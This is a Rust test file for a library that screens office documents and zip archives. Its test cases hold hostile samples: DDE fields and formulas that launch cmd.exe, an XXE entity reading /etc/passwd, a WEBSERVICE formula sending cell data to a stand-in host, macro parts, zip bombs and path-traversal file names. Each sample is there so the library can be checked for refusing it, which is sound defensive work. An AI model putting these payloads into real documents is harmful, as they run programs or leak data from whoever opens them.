// SPDX-License-Identifier: AGPL-3.0-only
//! Archives, letters and tables: what may be in them, and what may not.
#![allow(clippy::unwrap_used, clippy::arithmetic_side_effects)]

mod samples;

use capita_hostile::{feed, rounds};
use capita_safe::office::{check, Kind, Office, LIMITS};
use capita_safe::zipped::{unzip, zip, Limits, Piece, USUAL};
use capita_safe::Refusal;
use samples::{docx, odt, packed, xlsx};

fn look(pieces: &[(&'static str, String)]) -> Result<Office, Refusal> {
    check(&unzip(&packed(pieces), &LIMITS).unwrap())
}

fn code(pieces: &[(&'static str, String)]) -> &'static str {
    look(pieces).map_or_else(|no| no.code, |_| "taken")
}

fn with(
    mut pieces: Vec<(&'static str, String)>,
    name: &'static str,
    text: &str,
) -> Vec<(&'static str, String)> {
    pieces.push((name, text.into()));
    pieces
}

fn relation(kind: &str, target: &str, mode: &str) -> String {
    format!("<Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}\" Target=\"{target}\"{mode}/>")
}
const OUT: &str = " TargetMode=\"External\"";

#[test]
fn good_papers_are_taken() {
    let hyperlink = relation("hyperlink", "https://example.org/a", OUT);
    let found = look(&docx("", &hyperlink)).unwrap();
    assert_eq!(found.kind, Kind::Docx);
    assert!(found.hosts.contains("example.org"));
    assert_eq!(look(&xlsx("<f>SUM(A2:A3)*2</f>")).unwrap().kind, Kind::Xlsx);
    assert_eq!(look(&odt("")).unwrap().kind, Kind::Odt);
    let page = "<w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r>";
    assert_eq!(code(&docx(page, "")), "taken");
}

#[test]
fn letters_that_start_or_load_something() {
    for (body, relations, name) in [
        ("", relation("attachedTemplate", "http://x.example/t.dotm", OUT), "outside"),
        ("", relation("image", "http://x.example/a.png", OUT), "outside"),
        ("", relation("image", "file:///c:/a.png", OUT), "outside"),
        ("", relation("oleObject", "embeddings/a.bin", ""), "starts-programs"),
        ("", relation("vbaProject", "vbaProject.bin", ""), "macros"),
        ("", relation("hyperlink", "file:///c:/windows/a.exe", OUT), "odd-link"),
        ("", relation("hyperlink", "javascript:alert(1)", OUT), "odd-link"),
        ("", relation("subDocument", "http://x.example/a.docx", OUT), "outside"),
        ("", relation("somethingNew", "a.xml", ""), "unknown-part"),
        ("<w:altChunk r:id=\"rId9\"/>", String::new(), "outside"),
        ("<w:fldSimple w:instr=\"DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe\"/>", String::new(), "starts-programs"),
        ("<w:fldSimple w:instr=\"INCLUDEPICTURE http://x.example/a.png\"/>", String::new(), "outside"),
        // the name of a field in two pieces, in another case
        ("<w:r><w:fldChar w:fldCharType=\"begin\"/><w:instrText>dde</w:instrText><w:instrText>auto cmd</w:instrText><w:fldChar w:fldCharType=\"end\"/></w:r>", String::new(), "starts-programs"),
        // a field that writes the name of a field
        ("<w:r><w:fldChar w:fldCharType=\"begin\"/><w:fldChar w:fldCharType=\"begin\"/></w:r>", String::new(), "outside"),
        // another prefix for the same element
        ("<q:object xmlns:q=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><q:control/></q:object>", String::new(), "starts-programs"),
    ] {
        assert_eq!(code(&docx(body, &relations)), name, "{body}{relations}");
    }
    let dtd = "<!DOCTYPE a [<!ENTITY b SYSTEM \"file:///etc/passwd\">]><a>&b;</a>";
    assert_eq!(code(&with(docx("", ""), "word/styles.xml", dtd)), "types");
    for (name, no) in [
        ("word/vbaProject.bin", "macros"),
        ("word/activeX/activeX1.xml", "starts-programs"),
        ("customUI/customUI.xml", "starts-programs"),
        ("word/a.exe", "unknown-part"),
        ("word/media/a.emf", "old-drawing"),
        ("word/media/a.png", "unknown-part"),
    ] {
        assert_eq!(code(&with(docx("", ""), name, "MZ")), no, "{name}");
    }
    // a letter that says it has macros, but not which
    let mut says = docx("", "");
    let types = &mut says.first_mut().unwrap().1;
    *types = types.replace(
        "openxmlformats-officedocument.wordprocessingml.document.main+xml",
        "ms-word.document.macroEnabled.main+xml",
    );
    assert_eq!(code(&says), "macros");
}

#[test]
fn tables_that_reach_out() {
    for (cell, name) in [
        (
            "<f>WEBSERVICE(\"http://x.example/?\"&amp;A2)</f>",
            "outside",
        ),
        ("<f>_xlfn.WEBSERVICE(A2)</f>", "outside"),
        ("<f>cmd|'/c calc'!A1</f>", "starts-programs"),
        (
            "<f>HYPERLINK(\"http://x.example/\"&amp;A2,\"x\")</f>",
            "outside",
        ),
        ("<f>'[1]Sheet'!A1+'\\\\server\\a'!B1</f>", "outside"),
        ("<f>_xlfn.IMAGE(\"https://x.example/a.png\")</f>", "outside"),
        ("<f>HYPERLINK(\"https://x.example/\",\"x\")</f>", "taken"),
        ("<f>IF(A2=\"a|b\",1,2)</f>", "taken"),
    ] {
        assert_eq!(code(&xlsx(cell)), name, "{cell}");
    }
    for name in [
        "xl/externalLinks/externalLink1.xml",
        "xl/connections.xml",
        "xl/queryTables/queryTable1.xml",
    ] {
        assert_eq!(code(&with(xlsx(""), name, "<a/>")), "outside", "{name}");
    }
    let old = with(xlsx(""), "xl/macrosheets/sheet1.xml", "<a/>");
    assert_eq!(code(&old), "macros");
}

#[test]
fn open_documents_that_reach_out() {
    for (body, name) in [
        (
            "<text:a xlink:href=\"https://example.org\">x</text:a>",
            "taken",
        ),
        (
            "<text:a xlink:href=\"vnd.sun.star.script:a.b?language=Basic\">x</text:a>",
            "odd-link",
        ),
        (
            "<draw:image xlink:href=\"http://x.example/a.png\"/>",
            "outside",
        ),
        ("<draw:image xlink:href=\"Pictures/a.png\"/>", "taken"),
        (
            "<draw:object-ole xlink:href=\"./Object 1\"/>",
            "starts-programs",
        ),
        ("<draw:floating-frame xlink:href=\"a\"/>", "outside"),
        ("<draw:plugin xlink:href=\"a\"/>", "outside"),
        ("<text:section-source xlink:href=\"../a.odt\"/>", "outside"),
        ("<table:dde-link/>", "starts-programs"),
        (
            "<office:event-listeners><script:event-listener/></office:event-listeners>",
            "macros",
        ),
        ("<text:execute-macro/>", "macros"),
        (
            "<table:table-cell table:formula=\"of:=WEBSERVICE([.A1])\"/>",
            "outside",
        ),
        (
            "<table:table-cell table:formula=\"of:=COM.MICROSOFT.WEBSERVICE([.A1])\"/>",
            "outside",
        ),
        (
            "<table:table-cell table:formula=\"of:=SUM([.A1:.A2])\"/>",
            "taken",
        ),
    ] {
        assert_eq!(code(&odt(body)), name, "{body}");
    }
    let basic = with(odt(""), "Basic/Standard/Module1.xml", "<a/>");
    assert_eq!(code(&basic), "macros");
    let python = with(odt(""), "Scripts/python/a.py", "x");
    assert_eq!(code(&python), "macros");
}

#[test]
fn archives_have_limits() {
    let piece = |name: &str, bytes: Vec<u8>| Piece {
        name: name.into(),
        bytes,
    };
    let code = |bytes: &[u8], limits: &Limits| unzip(bytes, limits).unwrap_err().code;
    let small = Limits {
        pieces: 2,
        piece: 1_000,
        all: 1_500,
    };
    let bomb = zip(&[piece("a", vec![0; 1_000_000])]).unwrap();
    assert!(bomb.len() < 2_000);
    assert_eq!(code(&bomb, &small), "bomb");
    let two = zip(&[piece("a", vec![0; 900]), piece("b", vec![0; 900])]).unwrap();
    assert_eq!(code(&two, &small), "bomb", "together too much");
    let three = [piece("a", vec![]), piece("b", vec![]), piece("c", vec![])];
    assert_eq!(code(&zip(&three).unwrap(), &small), "too-much");
    for name in ["../a", "a/../../b", "/a", "c:a", "a\\b", "a\nb"] {
        let bad = zip(&[piece(name, vec![1])]).unwrap();
        assert!(
            matches!(code(&bad, &USUAL), "odd-name" | "damaged"),
            "{name:?}"
        );
    }
    // the same name twice, also in other letters: two programs, two files
    let twice = zip(&[piece("aa", vec![1]), piece("ab", vec![2])]).unwrap();
    for second in [b"aa", b"AA"] {
        let mut twice = twice.clone();
        while let Some(at) = twice.windows(2).position(|w| w == b"ab") {
            twice.splice(at..at + 2, *second);
        }
        assert_eq!(code(&twice, &USUAL), "two-faced");
    }
    assert_eq!(code(b"PK\x03\x04", &USUAL), "damaged");
}

#[test]
fn no_paper_breaks_the_reader() {
    let link = relation("hyperlink", "https://example.org/a", OUT);
    let good = [
        packed(&docx("<w:fldSimple w:instr=\"PAGE\"/>", &link)),
        packed(&xlsx("<f>HYPERLINK(\"https://x.example\",\"x\")</f>")),
        packed(&odt(
            "<text:a xlink:href=\"https://example.org\">x</text:a>",
        )),
    ];
    feed("papers", &good, rounds(2_000), |bytes| {
        if let Ok(pieces) = unzip(bytes, &LIMITS) {
            let _ = check(&pieces);
        }
    });
    // spoilt behind the packing, where most changes would only break a sum
    let body: Vec<Vec<u8>> = [
        docx("<w:fldSimple w:instr=\"PAGE\"/>", &link),
        xlsx("<f>A1</f>"),
        odt("<text:p/>"),
    ]
    .iter()
    .map(|p| p.last().unwrap().1.clone().into_bytes())
    .collect();
    feed("xml of papers", &body, rounds(4_000), |bytes| {
        for (mut pieces, name) in [(docx("", ""), "word/a.xml"), (odt(""), "a.xml")] {
            let mut all: Vec<Piece> = pieces
                .drain(..)
                .map(|(n, t)| piece_of(n, t.into_bytes()))
                .collect();
            all.push(piece_of(name, bytes.to_vec()));
            let _ = check(&all);
        }
        let _ = capita_safe::music::clean(bytes);
        let _ = capita_safe::svg::clean(bytes, &mut |p| Ok(p.to_vec()));
        let _ = capita_safe::subtitles::read(bytes);
    });
}

fn piece_of(name: &str, bytes: Vec<u8>) -> Piece {
    Piece {
        name: name.into(),
        bytes,
    }
}
